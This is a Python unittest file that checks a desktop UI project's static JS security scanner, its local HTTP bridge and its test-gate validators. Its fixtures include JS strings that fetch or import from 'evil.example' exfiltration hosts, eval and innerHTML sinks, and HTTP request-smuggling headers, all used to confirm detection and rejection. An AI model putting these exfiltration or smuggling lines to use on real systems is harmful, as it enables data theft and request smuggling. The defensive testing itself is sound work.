"""Regressions for desktop UI gate runners, CDP teardown, E2E bridge, and static JS checks."""

from __future__ import annotations

import importlib.util
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
NODE = shutil.which("node")


def _load_module(name: str, relpath: str):
    spec = importlib.util.spec_from_file_location(name, REPO / relpath)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class StaticJsSecurityTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.static_mod = _load_module("desktop_check_ui_static", "desktop/tests/check_ui_static.py")

    def test_comment_stripper_does_not_desync_on_string_template_or_regex_literals(self) -> None:
        src = (
            'const open = "/*";\n'
            'fetch("https://evil.example/exfil");\n'
            'const done = "*/";\n'
            'const tpl = `prefix /* ${/* inner */ /\\/*/} */`;\n'
            'const rx = /\\/*/;\n'
            'el.setHTMLUnsafe(data);\n'
            'Document.parseHTMLUnsafe(data);\n'
            '// benign comment mentioning fetch("https://ignored.example")\n'
            '/* block comment mentioning innerHTML */\n'
        )
        stripped = self.static_mod.strip_js_comments(src)
        self.assertIn('fetch("https://evil.example/exfil")', stripped)
        self.assertIsNotNone(self.static_mod.NETWORK.search(stripped))
        self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search("el.setHTMLUnsafe(x)"))
        self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search("Document.parseHTMLUnsafe(x)"))
        self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search("document.writeln(x)"))
        self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search(self.static_mod.strip_js_comments("document . writeln(x)")))
        self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search(self.static_mod.strip_js_comments("document /* c */ . write(x)")))
        self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search("(0, eval)(x)"))
        self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search("(0, window.eval)(x)"))
        self.assertNotIn("ignored.example", stripped)
        self.assertNotIn("innerHTML", stripped)

    def test_comment_stripper_resists_regex_after_parens_braces_and_dot_keywords(self) -> None:
        cases = [
            'if (ok) /a\\/*/.test(s); eval(code); /b*/.test(s);',
            'function f(){}\n/a\\/*/.test(s); window.x.innerHTML = q; /b*/.test(s);',
            'const r = o.in / 2; const s = "/"; const t = "//"; eval(1);',
            'const o = { a: 1 } / 2; const s = "/"; const t = "//"; eval(1);',
            'const f = function() {} / 2; const s = "/"; const t = "//"; eval(1);',
            'const g = () => {}\n/a[/*]/.test(s); eval(1); /b*/.test(s);',
            'x = c ? {} : {} / 2; const s = "/"; const t = "//"; eval(1);',
            'f(c ? 0 : {} / 2, "/", "//", eval(1));',
            'function g(){ return c ? 0 : {} / 2 + "/" + "//" + eval(1); }',
            'r = /x/ / 2; const s = "/"; const t = "//"; eval(1);',
            'r = /x/gi / 2; const s = "/"; const t = "//"; eval(1);',
            'export default {} / 2; const s = "/"; const t = "//"; eval(1);',
            'x = a?.b ? { k: 1 } : { v: 2 } / 2; const s = "/"; const t = "//"; eval(1);',
        ]
        for src in cases:
            with self.subTest(src=src):
                cleaned = self.static_mod.strip_js_comments(src)
                self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search(cleaned), cleaned)
        for imp_src in (
            'if (ok) /a\\/*/.test(s);\nimport "https://evil";\n/b*/.test(s);',
            'const c = 1, x = c ? 0 : {} / 2; const s = "/"; const t = "/*";\n'
            'import "https://evil.example/x.js";\nwindow.y.innerHTML = q;\nconst u = "*/";\n',
            'const r = /x/ / 2; const s = "/"; const t = "/*";\n'
            'import "https://evil.example/x.js";\nwindow.y.innerHTML = q;\nconst u = "*/";\n',
        ):
            with self.subTest(imp_src=imp_src):
                cleaned = self.static_mod.strip_js_comments(imp_src)
                self.assertTrue(self.static_mod.module_import_specifiers(imp_src))
                self.assertIsNotNone(self.static_mod.NETWORK.search(cleaned))
                if "innerHTML" in imp_src:
                    self.assertIsNotNone(self.static_mod.MARKUP_SINKS.search(cleaned))

    def test_module_import_specifiers_catch_bare_imports_and_reexports(self) -> None:
        src = (
            'import "./ok.js";\n'
            'import"https://cdn.example/evil.js";\n'
            'export{x}from"https://cdn.example/reexport.js";\n'
            'function f(){} export*from"../escape.js";\n'
            '// import "https://commented.example/skip.js";\n'
        )
        targets = self.static_mod.module_import_specifiers(src)
        self.assertEqual(targets, ["./ok.js", "https://cdn.example/evil.js", "https://cdn.example/reexport.js", "../escape.js"])


class HarnessBridgeHttpTests(unittest.TestCase):
    def _send_raw_and_count_responses(self, port: int, payload: bytes) -> tuple[int, bytes]:
        with socket.create_connection(("127.0.0.1", port), timeout=5) as sock:
            sock.settimeout(2.0)
            sock.sendall(payload)
            chunks: list[bytes] = []
            while True:
                try:
                    data = sock.recv(4096)
                except socket.timeout:
                    break
                if not data:
                    break
                chunks.append(data)
            raw = b"".join(chunks)
            return raw.count(b"HTTP/1.1 "), raw

    def test_strict_content_length_transfer_encoding_and_close_on_error(self) -> None:
        bridge = REPO / "desktop" / "tests" / "e2e" / "harness_bridge.py"
        with subprocess.Popen(
            [sys.executable, "-X", "utf8", "-B", str(bridge), "--no-gui"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        ) as proc:
            try:
                assert proc.stdout is not None and proc.stdin is not None
                ready_line = proc.stdout.readline()
                self.assertTrue(ready_line, "bridge produced no ready JSON line")
                port = json.loads(ready_line)["ui_port"]
                smuggled = b"GET /harness/state HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n"
                bad_cases = [
                    (b"Content-Length: not-a-number\r\n", b"400"),
                    (b"Content-Length: -5\r\n", b"400"),
                    (b"Content-Length: +3\r\n", b"400"),
                    (b"Content-Length: 1_0\r\n", b"400"),
                    ("Content-Length: \u0665\r\n".encode("utf-8"), b"400"),
                    (b"Content-Length: 0\r\nContent-Length: 5\r\n", b"400"),
                    (b"Transfer-Encoding: chunked\r\n", b"400"),
                    (b"Content-Length: 5000\r\n", b"413"),
                ]
                for hdr, code in bad_cases:
                    with self.subTest(hdr=hdr):
                        req = b"POST /harness/mode HTTP/1.1\r\nHost: 127.0.0.1\r\n" + hdr + b"\r\n" + smuggled
                        count, raw = self._send_raw_and_count_responses(port, req)
                        self.assertEqual(count, 1, raw)
                        self.assertTrue(raw.startswith(b"HTTP/1.1 " + code), raw)
                        self.assertIn(b"Connection: close", raw)
                proc.stdin.close()
                self.assertEqual(proc.wait(timeout=10), 0)
            finally:
                if proc.poll() is None:
                    proc.kill()
                    proc.wait(timeout=5)


class NodeGateAndCdpHardeningTests(unittest.TestCase):
    def _node(self, script: str, *args: str, env: dict[str, str] | None = None) -> str:
        if not NODE:
            self.skipTest("node is not on PATH")
        run = subprocess.run([NODE, "--input-type=module", "-e", script, *args], cwd=REPO, env=env, capture_output=True, text=True, timeout=30)
        self.assertEqual(run.returncode, 0, run.stdout + run.stderr)
        return run.stdout

    def test_root_runner_and_desktop_runner_enforce_sqlite_stubbed_with_flags(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            stub = Path(tmp) / "fake_run_test_ui.mjs"
            stub.write_text(
                'console.log(JSON.stringify({probe:"interactive_agent_human_surface",metric:"fps",fps:240,value:240,passed:true,sqlite_stubbed:true}));\n'
                'console.log(JSON.stringify({probe:"interactive_agent_human_surface",mode:"ci",e2e_checked:4,js_suites:13,passed:true}));\n',
                encoding="ascii",
                newline="\n",
            )
            env = {k: v for k, v in os.environ.items() if k != "RECURSION_ALLOW_SQLITE_WAL_STUB"}
            self._node(
                """
                import assert from "node:assert/strict";
                import { delegateToRunner, parseArgs } from "./tools/run_root_test_ui.mjs";
                import { validateFpsMetrics } from "./desktop/tests/run_test_ui.mjs";
                import { evaluateSurfaceFps } from "./desktop/tests/measure_surface_fps.mjs";

                const stub = process.argv[1];
                assert.equal(parseArgs(["--require-browser"]).mode, "ci");
                assert.equal(parseArgs(["--", "--ci"]).mode, "ci");
                assert.equal(parseArgs(["--", "--ci", "--require-browser"]).mode, "ci");

                for (const argv of [["--require-browser"], ["--", "--ci"], ["--ci", "--require-browser"]]) {
                  let out = "";
                  let err = "";
                  const rc = delegateToRunner(
                    stub, argv, process.cwd(),
                    { write(s) { out += s; } },
                    { write(s) { err += s; } },
                  );
                  assert.equal(rc, 1, JSON.stringify({ argv, out, err }));
                  const summary = JSON.parse(out.trim().split(/\\r?\\n/).pop());
                  assert.equal(summary.passed, false);
                  assert.equal(summary.reason, "fps_probe_sqlite_stubbed");
                }

                const good = {
                  probe: "interactive_agent_human_surface", metric: "fps", metric_scope: "browser_end_to_end",
                  value: 240, fps: 240, frame_mean_ms: 4.167, frame_p50_ms: 4.0, frame_p95_ms: 5.0, frame_p99_ms: 6.0,
                  server_fetch_fps: 260, server_fetch_p50_ms: 3.5, server_fetch_p95_ms: 4.5, end_to_end_fps: 240,
                  limit: 120, fps_limit: 120, unit: "hz", fps_unit: "hz", samples: 150, frames: 150, rounds: 1,
                  surface_mode: "real_browser_cdp", browser_available: true, browser_presented: true,
                  browser_presented_verified: true, production_transcript_verified: true, native_views_served: true,
                  live_server: true, live_http_verified: true, live_dom_verified: true, pixels_verified: true,
                  reused_dom_nodes: 200, canvas_patch_frames: 150, cdp_errors: 0, passed: true, sqlite_stubbed: true,
                };
                const denied = validateFpsMetrics(good, { requireLiveContract: true });
                assert.equal(denied.ok, false);
                assert.equal(denied.reason, "fps_probe_sqlite_stubbed");
                const opted = validateFpsMetrics(good, { requireLiveContract: true, allowSqliteStub: true });
                assert.equal(opted.ok, true);
                const reqBrowser = validateFpsMetrics(good, {
                  requireLiveContract: true, allowSqliteStub: true, requireBrowser: true,
                });
                assert.equal(reqBrowser.ok, false);
                assert.equal(reqBrowser.reason, "fps_probe_sqlite_stubbed");
                for (const badStub of [1, "true", "yes", {}, null]) {
                  const res = validateFpsMetrics({ ...good, sqlite_stubbed: badStub }, {
                    requireLiveContract: true, allowSqliteStub: true,
                  });
                  assert.equal(res.ok, false, String(badStub));
                  assert.equal(res.reason, "fps_probe_sqlite_stubbed");
                  const ev = evaluateSurfaceFps(
                    { ...good, runtime_mode: "compose_local_runtime", tail_append_frames: 100, sqlite_stubbed: badStub },
                    120,
                    { allowSqliteStub: true },
                  );
                  assert.equal(ev.passed, false, String(badStub));
                }
                """,
                str(stub),
                env=env,
            )

    def test_ga_gate_refuses_missing_or_empty_latency_records(self) -> None:
        self._node(
            """
            import assert from "node:assert/strict";
            import { EXPECTED_CHECKS, evaluateResultsContent } from "./desktop/tests/run_test_ui.mjs";
            import { COUNTERS } from "./desktop/tests/e2e/run_ui_e2e.mjs";

            const zeros = Object.fromEntries(COUNTERS.map((k) => [k, 0]));
            const baseLines = [
              ...EXPECTED_CHECKS.map((id) => JSON.stringify({ id, engine: "chromium", verdict: "PASS", word: "ok", ms: 1 })),
              JSON.stringify({ engine: "chromium", counters: zeros }),
            ];

            const missing = evaluateResultsContent(baseLines.join("\\n") + "\\n", {
              browsers: ["chromium"], gate: "ga", platform: "linux",
            });
            assert.equal(missing.ok, false);
            assert.equal(missing.reason, "missing_engine_latency");

            const empty = evaluateResultsContent(
              [...baseLines, JSON.stringify({ engine: "chromium", latency: {} })].join("\\n") + "\\n",
              { browsers: ["chromium"], gate: "ga", platform: "linux" },
            );
            assert.equal(empty.ok, false);
            assert.equal(empty.reason, "missing_ga_latency_metric");

            const partialLinux = evaluateResultsContent(
              [...baseLines, JSON.stringify({ engine: "chromium", latency: { desktop_stop_confirm_p95: 20 } })].join("\\n") + "\\n",
              { browsers: ["chromium"], gate: "ga", platform: "linux" },
            );
            assert.equal(partialLinux.ok, false);
            assert.equal(partialLinux.reason, "missing_ga_latency_metric");

            const fullLinux = evaluateResultsContent(
              [...baseLines, JSON.stringify({ engine: "chromium", latency: { desktop_stop_confirm_p95: 20, gui_stop_under_load_max: 500 } })].join("\\n") + "\\n",
              { browsers: ["chromium"], gate: "ga", platform: "linux" },
            );
            assert.equal(fullLinux.ok, true);

            const win32Ok = evaluateResultsContent(
              [...baseLines, JSON.stringify({ engine: "chromium", latency: { desktop_stop_confirm_p95: 20 } })].join("\\n") + "\\n",
              { browsers: ["chromium"], gate: "ga", platform: "win32" },
            );
            assert.equal(win32Ok.ok, true);

            const badGate = evaluateResultsContent(baseLines.join("\\n") + "\\n", {
              browsers: ["chromium"], gate: "GA", platform: "linux",
            });
            assert.equal(badGate.ok, false);
            assert.equal(badGate.reason, "invalid_gate");
            """,
        )

    def test_cdp_wait_for_event_aborts_cleanly_on_close_and_unrefs_timer(self) -> None:
        self._node(
            """
            import assert from "node:assert/strict";
            import { CdpClient } from "./desktop/tests/_cdp_driver.mjs";

            const timers = [];
            const origSet = globalThis.setTimeout;
            const origClear = globalThis.clearTimeout;
            globalThis.setTimeout = (fn, ms) => {
              const t = { fn, ms, unrefed: false, cleared: false, unref() { this.unrefed = true; return this; } };
              timers.push(t);
              return t;
            };
            globalThis.clearTimeout = (t) => { if (t) t.cleared = true; };
            try {
              const ws = new EventTarget();
              ws.readyState = 1;
              ws.close = () => {};
              const cdp = new CdpClient(ws);
              const pending = cdp.waitForEvent("Page.loadEventFired", () => true, 12000);
              assert.equal(timers.length, 1);
              assert.equal(timers[0].unrefed, true);
              cdp.close();
              await assert.rejects(pending, /closed/i);
              assert.equal(timers[0].cleared, true);
              await assert.rejects(cdp.waitForEvent("Page.loadEventFired", () => true, 500), /closed/i);
            } finally {
              globalThis.setTimeout = origSet;
              globalThis.clearTimeout = origClear;
            }
            """,
        )

    def test_e2e_runner_rejects_empty_browsers_and_handles_bridge_errors_and_teardown(self) -> None:
        self._node(
            """
            import assert from "node:assert/strict";
            import { parseArgs, startBridge, stopBridge } from "./desktop/tests/e2e/run_ui_e2e.mjs";
            import { normalizeBrowserArgs, runBrowserMode } from "./desktop/tests/run_test_ui.mjs";

            const req = ["--python", "py", "--out", "o", "--results", "r"];
            assert.throws(() => parseArgs([...req, "--browsers", ""]), /browsers/i);
            assert.throws(() => parseArgs([...req, "--browsers", ",,"]), /browsers/i);
            assert.throws(() => parseArgs([...req, "--browsers", "chromium, "]), /browsers/i);
            assert.throws(() => parseArgs([...req, "--browsers", "chromium,chromium"]), /browsers/i);
            assert.throws(() => parseArgs([...req, "--gate", "GA"]), /gate/i);
            assert.throws(() => parseArgs([...req, "--gate", "--capture-screenshots"]), /missing value/i);
            assert.deepEqual(parseArgs([...req, "--browsers", "chromium, webkit"]).browsers, ["chromium", "webkit"]);
            assert.deepEqual(normalizeBrowserArgs([...req, "--browsers", "chromium, webkit"]).browsers, ["chromium", "webkit"]);
            const badGateRun = runBrowserMode([...req, "--gate", "GA"], { quiet: true });
            assert.equal(badGateRun.exitCode, 1);
            assert.equal(badGateRun.report.reason, "invalid_gate");
            const swallowed = runBrowserMode([...req, "--gate", "--capture-screenshots"], { quiet: true });
            assert.equal(swallowed.exitCode, 1);
            assert.equal(swallowed.report.reason, "missing_flag_value");
            await assert.rejects(startBridge("definitely-nonexistent-python-binary-xyz", 2000), /spawn|ENOENT|exited|ended/i);

            const bridge = await startBridge(process.argv[1], 10000);
            assert.equal(typeof bridge.info.ui_port, "number");
            await stopBridge(bridge.child, 4000);
            assert.notEqual(bridge.child.exitCode, null);
            """,
            sys.executable,
        )

    def test_measure_surface_fps_guards_ready_dir_cleanup_and_cdp_tree_kill(self) -> None:
        self._node(
            """
            import assert from "node:assert/strict";
            import { spawn } from "node:child_process";
            import { readFileSync } from "node:fs";
            import { findBrowserBinary, terminateProcessTree } from "./desktop/tests/_cdp_driver.mjs";

            assert.equal(findBrowserBinary({ recursion_ui_no_browser: "1" }, "win32"), null);
            const sleeper = spawn(process.execPath, ["-e", "setInterval(() => {}, 1000)"], {
              stdio: "ignore", detached: process.platform !== "win32",
            });
            await terminateProcessTree(sleeper);
            assert.ok(sleeper.exitCode !== null || sleeper.signalCode !== null);
            const cdpSrc = readFileSync("desktop/tests/_cdp_driver.mjs", "utf8");
            assert.match(cdpSrc, /waitChildExit\\(child,\\s*(?:3500|4000|4500|5000)\\)/);
            assert.match(cdpSrc, /Number\\.isInteger\\([^)]*\\)[^\\n]*>\\s*0/);
            assert.match(cdpSrc, /windowsHide:\\s*true/);
            const fpsSrc = readFileSync("desktop/tests/measure_surface_fps.mjs", "utf8");
            assert.match(fpsSrc, /ACTIVE_READY_DIRS/);
            """,
        )


if __name__ == "__main__":
    unittest.main()
